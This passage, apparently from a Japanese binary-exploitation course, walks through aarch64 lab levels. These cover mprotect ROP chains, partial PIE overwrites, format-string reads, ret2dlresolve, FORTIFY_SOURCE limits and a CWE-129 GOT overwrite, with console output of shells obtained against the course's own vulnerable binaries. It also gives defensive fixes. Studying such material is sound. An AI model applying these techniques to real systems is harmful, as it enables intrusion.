- 3 引数は `gadget_set_x0/x1/x2`、syscall 番号は `gadget_set_x8` で `226`（`__NR_mprotect`）
- スタックのページアドレスは Lv6 のリーク（保存 x29 = `buf+264`）から `x29 & ~0xFFF`
- シェルコードは `read` 版なので空白文字の制約が無く、そのまま置ける
- **ページ境界を跨ぐと片方しか実行可能にならない**ので、`page` と `page+0x1000` の2回呼ぶ。跨いでいなければ2回目は `ENOMEM` で無害（戻り値は見ない）

ここで aarch64 特有の罠を踏んだ。**`ret` は `br x30` であって pop ではない**。既存の `gadget_syscall` は `svc #0 ; ret` だが、`svc` は x30 を変えないので、`ret` が同じガジェットに戻って `svc` を無限に繰り返す。strace では `mprotect` が 22 万回呼ばれていた。そこで `gadget_svc_jmp_sp`（`svc #0 ; mov x16, sp ; br x16`）を足して、`svc` の直後にスタックへ分岐させている。2回目の mprotect のあいだを繋ぐのは `gadget_svc_next`（`svc #0 ; ldp x30, xzr, [sp], #16 ; ret`）。

このガジェットを最初 `ldr x30, [sp], #8`（8 バイトだけ進む）で書いたら **`SIGBUS`（`BUS_ADRALN`）** で落ちた。aarch64 は SP をベースにしたアクセスで 16 バイト境界を要求するので、SP を 8 だけ動かすと次の `ldp` で即死する。16 バイト単位で動かし、余りは捨てる（`xzr` に受ける）のが正解。

### 5.23. Lv18: PIE の下位 2 バイトだけ書き換える

`hello_aarch64_piebrute` は fork サーバで、`outer → vuln` の `memcpy` が 256 バイトのバッファを越える（[`hello_aarch64_piebrute.c`](../hello_aarch64_piebrute.c)）。カナリアは無効にして、PIE だけを見る題材にしてある。溢れた先で壊れるのは `outer` の保存 x29/x30 で、`outer` の戻り先は main の途中＝バイナリ内のアドレス。つまり**下位 2 バイトを書けば、64KB ブロック内の好きな位置に飛ばせる**。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 18
[+] k=0 v=0x2068 win=0x2068（1 回目で当たり）
child ok
PWNED_PIE_AARCH64
```

ここで仮説が1つ外れた。当初は「ページ番号の 4 ビットが不明なので 16 通り総当たり」のつもりだったが、**この箱の PIE ベースは 64KB 境界に置かれる**（実測 20/20 で下位 16 ビットが 0）。つまり下位 2 バイトはバイナリ内のオフセットで完全に決まり、総当たりは要らない。ページ境界までしか揃わない環境では 16 通りになるので、その場合は Lv13 と同じ fork 総当たりで 16 回試せばよい（コードも 16 通りを回す形にしてある）。

win を main から離すために、`filler()` という `.space 0x1000` の詰め物を挟んでページを1つ以上動かしている。これが無いと win が main と同じページに入ってしまい、「別ページに飛ぶ」題材にならない。

### 5.24. Lv19: `%s` で任意の場所を読む

`%p` は値を出すだけだが、`%s` は**ポインタの先を読む**。printf の可変長引数は 9 個目からスタックから取られるので、この題材では `buf+64` が 17 番目の引数になる。つまり `buf+64` に読みたいアドレスを 8 バイト置けば、`%17$s` がその場所の生バイトを出してくれる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 19
[+] pie=0xc98a62e30000 printf@got=0xc98a62e4ffb8 -> 0xf3ffbdf8f8a0 libc=0xf3ffbdf40000 (attempt 1)
libc 先頭 4 バイト: b'\x7fELF'
```

流れはこう。`printf@got` を読んで libc の `printf` のアドレスを取り、そこから libc のベースを出す。次に**そのベースそのもの**を読んで先頭が `\x7fELF` か確かめる。2回目が通れば「計算したアドレスを本当に読めている」ことになる（**防御側の対策**: `printf(buf)` を `printf("%s\n", buf)` に直し `-Werror=format-security` で防ぐ。`%s` は書き込み権限と無関係に読めるため RELRO でも防げない）。

`scanf("%s")` は空白でしか切らないので、アドレスに含まれる NUL はそのまま置ける（禁じ手は `0x09`〜`0x0d` と `0x20` だけ）。もし当たったアドレスに空白バイトが混じったら、そのプロセスは捨ててやり直す。

詰めの `A` を `\x00` にしたのが小技で、scanf は NUL も普通のバイトとして書くので、printf は書式文字列の直後で止まる。`A` で埋めると、その A とポインタのバイト列が出力に混ざってリークの切り分けが面倒になる。

### 5.25. Lv20: 静的リンク（libc 無し）で syscall を直に組む

`hello_aarch64_static` は `-static -no-pie -fno-stack-protector` でビルドした約 700KB のバイナリ（手元の 1 例で 717576 B。**サイズと `__getpid` の位置はリンクする libc.a 次第**で、CI の aarch64 ランナーでは 694KB / `0x40b300` だった）（[`hello_aarch64_static.c`](../hello_aarch64_static.c)）。**libc.so が無いので、ret2libc も GOT 書き換えも `%s` のリークも使えない**。その代わり libc.a のコードがバイナリ内に入っているので、`svc #0` は 134 個ある（この個数も libc.a 次第）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 20
[+] execve via libc.a の svc=0x40b448（PIE 無し・libc.so 無し）
uid=1001(takano32) ...
aarch64
PWNED_STATIC_AARCH64
```

- No PIE なのでリークは要らない。canary は `-fno-stack-protector` で切ってある
- `svc #0 ; ret` は `__getpid` の中（`0x40b448`）のを借りた。自前のガジェットを置かなくても syscall は打てる、というのが静的リンクの面白いところ
- チェーンは `set_x0=/bin/sh`、`set_x1=argv_static`、`set_x2=NULL`、`set_x8=221`、`svc` の5手

`checksec` はこのバイナリを canary **yes** と報告するが、これは libc.a の `__stack_chk_fail` 参照を拾っているだけで、`vuln` 自体にはカナリアが付いていない。静的リンクでは checksec の判定を鵜呑みにできない例になっている。

### 5.26. Lv21: ret2dlresolve（libc を漏らさず `system` を解決させる）

`hello_aarch64_dl` は部分 RELRO（`-Wl,-z,relro,-z,lazy`）で、`stage[1024]` が `.bss` にある。1回目の `read` で偽の `Elf64_Sym` / `Elf64_Rela` / シンボル名を `stage` に置き、2回目の `read` でスタックを溢れさせて戻り先を奪う（[`hello_aarch64_dl.c`](../hello_aarch64_dl.c)、原典: **Nergal, Phrack 58 §5, 2001**）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 21
[+] sym_index=5484 F=0x42aa98 plt0=0x4005b0（libc のリーク無し）
uid=1001(takano32) ...
aarch64
PWNED_DLRESOLVE_AARCH64
```

x86_64 との違いが2つある。

**1. relocation の指定がスタックではなく `x16`。** x86 は `push reloc_index` だが、aarch64 の PLT0 は `stp x16, x30, [sp, #-16]!` で `x16` を積み、`_dl_runtime_resolve` が

```text
reloc_arg = 3 * (&GOT[n] - &GOT[2]) - 24
```

を計算する（glibc `sysdeps/aarch64/dl-trampoline.S` の実装）。`&GOT[n]` は計算にしか使われず参照されないので、`x16` に任意の 64 ビット値を入れれば `reloc_arg` を好きな値にできる。`reloc_arg` は**バイトオフセット**（インデックスではない）で、`&GOT[3]` を渡すと 0 になる。

**2. `_dl_fixup` が `DT_VERSYM` を `sym_index` で引く。** 偽シンボルは `.bss` に置くので index が 5484 になり、`vernum + 2 * 5484` はバイナリのセグメントの隙間（`0x402ee4`、未マップ）を指して `SEGV_MAPERR` で落ちる。そこで**先に `mmap(0x402000, 0x2000, RW, MAP_FIXED|ANON|PRIVATE)` でその穴を埋めてから**解決させる。0 が返って `version = NULL` になり、版なしで解決される。

`system` から戻ると戻り先が無いので SIGSEGV で終わるが、判定は `PWNED_DLRESOLVE_AARCH64` の出力で行う。

### 5.27. 段階の対応表（aarch64）

| x86_64 版の段階 | aarch64 版 | バイナリ | 実測結果 |
| --- | --- | --- | --- |
| Lv1 緩和なし | [Lv1](#51-main-単体では取れない) | `hello_aarch64`（ASLR 無効） | PWNED |
| Lv2 ASLR | [Lv2](#513-lv2-の対照実験-固定アドレスを殺しているのは-pieaslr-ではない) | `hello_aarch64`（ASLR 有効） | PWNED（可変アドレスを含まない）。対照の `hello_aarch64_pie` は SIGSEGV |
| Lv3 NX | [Lv3](#511-lv3-の対照実験-nx-が止めるのはスタック上のコード) | `hello_aarch64_nx` | PWNED（.text ガジェットなので NX 無関係）。スタック上のコードは SIGSEGV |
| Lv3 の後半（libc に落とす） | [Lv10](#512-lv10-libc-を漏らして-ret2libc) | `hello_aarch64_read` | PWNED（libc を漏らして system。`uid=` で確認） |
| Lv10 防御フル | [Lv4](#56-lv4-既定防御フルでは届かないカナリアで-abort) | `hello_aarch64_prot` | 不可（canary で abort） |
| Lv5 書式文字列（リーク） | [Lv5](#57-lv5書式文字列は-x86_64-と同じ流れで通る) | `hello_aarch64_fmt` | PWNED（`%41$p`/`%43$p` で canary + PIE） |
| Lv5 の書き込み側 | [Lv12](#517-lv12-書式文字列の書き込みhn) | `hello_aarch64_fmt` | PWNED（`%hn` で戻り先を書き換え） |
| Lv6 `read()` | [Lv6](#59-lv6read0-buf-512-canary-を漏らして戻しx30-から-pie-を漏らして陥落) | `hello_aarch64_read` | PWNED（canary 復元 → x30 リーク → 乗っ取り） |
| 番外 ret2win | [Lv7](#510-lv7-ret2winwin-を戻り先にするだけ) | `hello_aarch64_win` | PWNED_RET2WIN_AARCH64 |
| 番外 safe | [Lv8](#514-lv8-溢れないを長さで示す) | `hello_aarch64_safe` | 溢れない（300/4096 バイトとも 255 文字で切り詰め、exit 0） |
| 番外 global | [Lv9](#515-lv9-グローバル変数に置くとカナリアは付かないが戻り先にも届かない) | `hello_aarch64_global` | カナリア無し・戻り先にも届かない。300〜2048 バイトは exit 0、4096 バイト以上で SIGSEGV（実測） |
| 番外 `gets` | — | — | 未移植（C23 ではコンパイル不可。x86_64 版と同じ） |
| Lv2 / Lv20 と同じ手順 | [Lv11](#516-lv11-rop-チェーン) | `hello_aarch64_nx` | ROP チェーンで execve を組み立てる（NX 有効）。x64 は Lv20（静的リンク）のチェーンが同じことを `.text` ガジェットだけで示しているので、独立した段階は作らない |
| [Lv12](./x64.md#レベル-12-fork-サーバで-canary-を1バイトずつ総当たりaarch64-の-lv13-と対) | [Lv13](#518-lv13-fork-サーバの-canary-総当たり) | `hello_aarch64_fork` / `hello_fork` | fork サーバの canary 総当たり（700〜1300 回 / x64 は 563〜1169） |
| SROP（x64 は[付録D.6](./cross_qemu.md#d6-x64-の-srop-段階qemu-越しに通した)） | [Lv14](#519-lv14-sroprt_sigreturn) | `hello_aarch64_big` | SROP で全レジスタ復元 → execve |
| [Lv7](./x64.md#レベル-7-部分-relro-の-got-を書き換えるaarch64-の-lv15-と対) | [Lv15](#520-lv15-got-書き換え部分-relro) | `hello_aarch64_fmt_lazy` / `hello_fmt_lazy` | 部分 RELRO の `printf@got` を `system` に（両アーキで実測） |
| [Lv10](./x64.md#レベル-10-保存-rbp-を壊して-leave-ret-でピボットaarch64-の-lv16-と対) | [Lv16](#521-lv16-フレームポインタ経由のスタックピボット) | `hello_aarch64_pivot` / `hello_pivot` | x29（rbp）を壊して sp をピボット（x64 は `leave; ret`） |
| Lv17（`levels_x64/lv17_mprotect.py`） | [Lv17](#522-lv17-mprotect-で-nx-を実行時に外す) | `hello_aarch64_read` | `mprotect` で NX を外してスタック実行（qemu 越しでも見えるので Lv1 の代替にした段階） |
| [Lv13](./x64.md#レベル-13-pie-の下位2バイトだけ書き換えるaarch64-の-lv18-と対) | [Lv18](#523-lv18-pie-の下位-2-バイトだけ書き換える) | `hello_aarch64_piebrute` / `hello_pie` | 戻り先の下位 2 バイトだけ書き換える（両アーキとも fork サーバで同一ベースのまま総当たり。qemu はベース固定なので 1 通りで当たる） |
| [Lv8](./x64.md#レベル-8-s-で任意の場所を読むaarch64-の-lv19-と対) | [Lv19](#524-lv19-s-で任意の場所を読む) | `hello_aarch64_fmt` / `hello_fmt` | `%17$s`（x64 は `%18$s`）で任意のアドレスを読む |
| [Lv9](./x64.md#レベル-9-静的リンクlibc-無しで-syscall-を直に組むaarch64-の-lv20-と対) | [Lv20](#525-lv20-静的リンクlibc-無しで-syscall-を直に組む) | `hello_aarch64_static` / `hello_static` | 静的リンクで libc 無し・syscall 直叩き（両アーキで実測） |
| [Lv11](./x64.md#レベル-11-ret2dlresolve-で-libc-を漏らさず-system-を呼ぶaarch64-の-lv21-と対) | [Lv21](#526-lv21-ret2dlresolvelibc-を漏らさず-system-を解決させる) | `hello_aarch64_dl` / `hello_dl` | ret2dlresolve（libc のリーク無し・両アーキで実測） |
| [レベル14](./x64.md#レベル-14-fortify_source-が止めるものaarch64-の-lv22-と対) | [Lv22](#529-lv22-fortify_source-が止めるもの) | `hello_aarch64_fmt_fortify` / `hello_fmt_fortify` | FORTIFY は `%n` と位置指定 `%N$` を止めるが、素の `%p` 連打は通る（両アーキで実測） |
| [レベル17](./x64.md#レベル-17-範囲検査の無い添字で未解決-got-を書き換えるaarch64-の-lv23-と対) | [Lv23](#530-lv23-範囲検査の無い添字cwe-129) | `hello_aarch64_idx` / `hello_idx` | 範囲検査の無い添字で未解決 GOT を書き換える（相対インデックスは PIE のベースで打ち消し合う。両アーキで実測） |

x64 の段階番号は**講義番号**（aarch64 と同じ並び）で、第4章の「レベル N」とは別の番号。対応は、レベル1〜6 → `Lv1`〜`Lv6`、レベル7 → `Lv15`（GOT）、レベル8 → `Lv19`（`%s` 読み）、レベル9 → `Lv20`（静的リンク）、レベル10 → `Lv16`（ピボット）、レベル11 → `Lv21`（ret2dlresolve）、レベル12 → `Lv13`（fork の canary）、レベル13 → `Lv18`（PIE の下位2バイト）、レベル14 → `Lv22`（FORTIFY）、レベル15 → `Lv12`（書式文字列の書き込み）、レベル16 → `Lv11`（引数を積む ROP チェーン）、レベル17 → `Lv23`（範囲検査の無い添字）、番外編 → `Lv7`（ret2win）・`Lv8`（safe）・`Lv9`（global）。`Lv14`（SROP、付録D.6）と `Lv17`（mprotect、付録D.5）は第4章の独立した「レベル」節を持たず、台帳と `--list` および付録に出る。`make list` が3アーキを講義番号で横に並べた正。

armhf（32bit ARM）の段階と aarch64 の対応・本編解説は [付録D.3](./cross_qemu.md#d3-32bit-armarmhf) にまとめてある。

`global` の差は面白いところで、aarch64 では 300〜2048 バイト書いても exit 0 で終わり、4096 バイト以上で .bss の先を壊して SIGSEGV になる（x86_64 版は 5000 バイトまで exit 0、20000 バイトで `malloc(): corrupted top size`）。壊れ方がアーキで違うので、この段階は「落ちないこと」だけを主張する。

### 5.28. 測定: ASLR と canary のエントロピー

「総当たりできるか」を勘で決めないために、実際に測る道具を置いた（[`entropy.py`](../entropy.py)、`--arch aarch64|x64`）。aarch64 を 200 回サンプルした実測値はこう。

```console
$ /usr/bin/python3 entropy_aarch64.py --n 200
PIE: n=200 ユニーク=200 ページ換算レンジ=8575309136 （約 2^33） 低位12ビットは常に0=True
     最小=0xaaad54090000 最大=0xca9f615e0000
canary: n=200 ユニーク=200
     最下位バイトが 0x00 の割合=200/200
     byte0: 種類=1 平均=0.0
     byte1: 種類=137 平均=132.1
     ...
```

- PIE ベースは 200 回すべて違う値で、レンジは約 2^33 ページ。**総当たりが非現実的なのは桁の数ではなく「1 回あたりのコスト」のため** —— 2^33 を毎秒 100 万回試せれば**約 2.4 時間**で済んでしまう（`2^33 / 10^6 = 8590 秒`）。実際の 1 回はプロセスの起動とクラッシュ判定を含むのでミリ秒〜それ以上かかり、そこが効いて年単位になる（Lv13 の fork サーバでも毎秒数百回の実測）。低位 12 ビットが常に 0 なのはページ境界だから
- **`ページ換算レンジ` はエントロピーではなく「サンプルの最大−最小」**なので、200 回で 200 通り出たことを「2^33 通りある」と読み替えないこと。**上限はサンプル数で決まる**（8 回しか取らないと、どれだけ広くても「8 通り」しか見えない）
- canary は 200 回すべて別の値。最下位バイトは必ず `0x00`（`0` 終端で `puts` が止まる理由でもある）。残り 7 バイトはそれぞれ 132〜146 種類で、ほぼ一様。つまり実効 56 ビット
- ただし **Lv13 の fork サーバでは 1 プロセス内で値が固定**なので、この 56 ビットは「プロセスをまたぐと効くが、fork を繰り返すサーバでは 1 バイトずつ潰せる」ことになる。数字と攻撃の関係がここで繋がる

`--arch x64` では同じものを x64 の題材（`hello_pie` / `hello_fmt`）で測る。**下位 16 ビットが何通りあるか**を出すので、Lv18 で何通り試す必要があるかの根拠になる。

```console
$ /usr/bin/python3 entropy.py --arch aarch64 --n 30
PIE: n=30 ユニーク=30 ページ換算レンジ=8285109040 （約 2^33） 低位12ビットは常に0=True
     下位16ビット: ['0x0']（1 通り） ← 下位2バイト書き換えで試す候補数

$ /usr/bin/python3 entropy.py --arch x64 --n 8        # この箱（qemu 越し）
PIE: n=8 ユニーク=1 ページ換算レンジ=0 （約 2^0） 低位12ビットは常に0=True
     最小=0x555555556000 最大=0x555555556000
     下位16ビット: ['0x6000']（1 通り）
```

- **aarch64 は下位 16 ビットが 30/30 で `0x0`**（64KB 境界）なので、下位2バイト書き換えの候補は実質1つ。x64 ネイティブは 4KB 境界までしか揃わず値も毎回動くので 16 通り必要で、そこが Lv18 を fork サーバにした理由
- qemu 越しの x64 はベースが固定されるので 1 通り（測定値は[付録D.5](./cross_qemu.md#d5-qemu-越しの検証をどこまで信用するか)）。**同じ段階が環境によって 1 通りにも 16 通りにもなる**のがこの段階の面白さ

### 5.29. Lv22: FORTIFY_SOURCE が止めるもの

`hello_aarch64_fmt_fortify`（`hello_aarch64_fmt` と同じソースを `-O1 -D_FORTIFY_SOURCE=2` でビルド。**FORTIFY は -O1 以上でしか効かない**）。x64 のレベル14（Lv22）と同じ3つの顔が aarch64 でも出る:

```console
$ /usr/bin/python3 exploit_aarch64.py --level=Lv22
1) 素の %p 連打: rc=0 canary=b'0x…00' → 通る      ← 40 番目が canary
FORTIFY_LEAK_PLAIN_OK
2) 位置指定 %41$p: rc=-6 → 止まった                ← *** invalid %N$ use detected ***
FORTIFY_NDOLLAR_BLOCKED
3) %hn の書き込み: rc=-6 → 止まった                 ← *** %n in writable segments detected ***
FORTIFY_WRITE_BLOCKED_AARCH64
```

- 素の `%p` 連打では **40 番目**が canary。**Lv5 の `%41$p` と 1 つずれるのはビルド差**で、位置指定の数え方ではない（同一プロセスで実測: `%41$p` == 41 番目の `%p`。`-O0` の `hello_aarch64_fmt` は 41 番目、`-O1` の FORTIFY 版は 40 番目）
- **Lv12（`%hn` で戻り先を書く）と Lv15（GOT 書き換え）は、この題材では FORTIFY があると不可能**（`buf` がスタック上なので書き込み口が消える）。リーク側は素の `%p` 連打で残る
- **`%n` が止まるのは「書式文字列が書き込み可能なメモリにあるとき」だけ**。glibc の `__printf_chk` はその条件で `*** %n in writable segments detected ***` / `*** invalid %N$ use detected ***` を出して abort する。本教材の題材は `printf(buf)` で **`buf` がスタック上（書き込み可）**なので止まるが、書式が `.rodata` のリテラルなら `%n` は**そのまま通る**（この箱で実測: `printf("A%n", &x)` は `x=1`・rc=0 で abort しない。スタックの書式に差し替えると abort）
- **FORTIFY は溢れそのものは止めない**。Lv22 の題材は canary も有効なので、「止めたのが FORTIFY か canary か」は切り分けが要る（Lv22 が見ているのは書き込みの abort で、溢れの停止ではない）
- checksec は `fortify_source: yes` を報告する（この段階の `expect` には `fortify_source` も入れてある）


### 5.30. Lv23: 範囲検査の無い添字（CWE-129）

`hello_idx.c`（**3アーキ共通**。マーカーだけ `-DMARKER` で差し替える）を、**canary・NX・PIE・ASLR を
全部有効にしたまま**攻略する段階。穴は題材の 1 行:

```c
char grid[64];       /* .bss。この表の bounds は誰も見ていない */
grid[i] = (char)v;   /* i は long。負でも巨大でも通る（CWE-129） */
```

`i` は相対オフセットなので **PIE のベースで打ち消し合う**（リーク不要）。`-z lazy`（部分 RELRO）
なので `fflush` の GOT はまだ自分の遅延スタブを指したまま。そこを `win()` に向け替えると、
main の最後の `fflush(stdout)` で `win` が走る。

```console
$ /usr/bin/python3 exploit_aarch64.py --level=Lv23
[*] base=0xbff497b60000 win=0xbff497b609e8 fflush@got(未解決)=0xbff497b607f0 grid=0x20068
[*] 書き換えたのは下位 2 バイト（上位 6 バイトはベースのまま）: byte0=0xe8@grid[-40], byte1=0x09@grid[-39]
index? value? stored -40 232
index? value? stored -39 9
index? PWNED_IDX_AARCH64_LV23
[*] exit status = 0
```

- 書いたのは **2 バイトだけ**（上位 6 バイトはベースのまま）。aarch64 はページが 64KB なので
  PIE のベースは下位 16 ビットが 0 になり、リンク時の下位バイトがそのまま使える（実測 5/5 同値）
- **canary は無関係**（リターンアドレスを触っていない）。**NX も無関係**（コードを置いていない）。
  **PIE も無関係**（インデックスは相対）。止まるのは **RELRO=full** のときだけ（GOT が読み取り専用）
- つまり「緩和策を積めば安全」ではなく、**範囲検査の欠如（CWE-129）を止めるのは呼び出し側の検査だけ**

x86_64 と armhf は同じ題材・同じ手順だが、ベースの扱いだけが違う（[レベル 17](./x64.md#レベル-17-範囲検査の無い添字で未解決-got-を書き換えるaarch64-の-lv23-と対) と [D.3](./cross_qemu.md#d3-32bit-armarmhf)）:

- **x86_64**: ページが 4KB なのでベースのビット 12-15 が乱数。リンク時の下位バイトで書くと
  実測では `0x5555555511e9` に飛んで SIGSEGV した。検証ハーネスから `/proc/<pid>/maps` で
  ベースを読み、未解決 GOT の実際の値も `/proc/<pid>/mem` で見てから違うバイトだけを書く
- **armhf**: qemu-arm はゲストの ASLR を実装しないので配置は固定。実測は GOT `0x400508` /
  `win` `0x400690` で、下位 2 バイトの書き換え
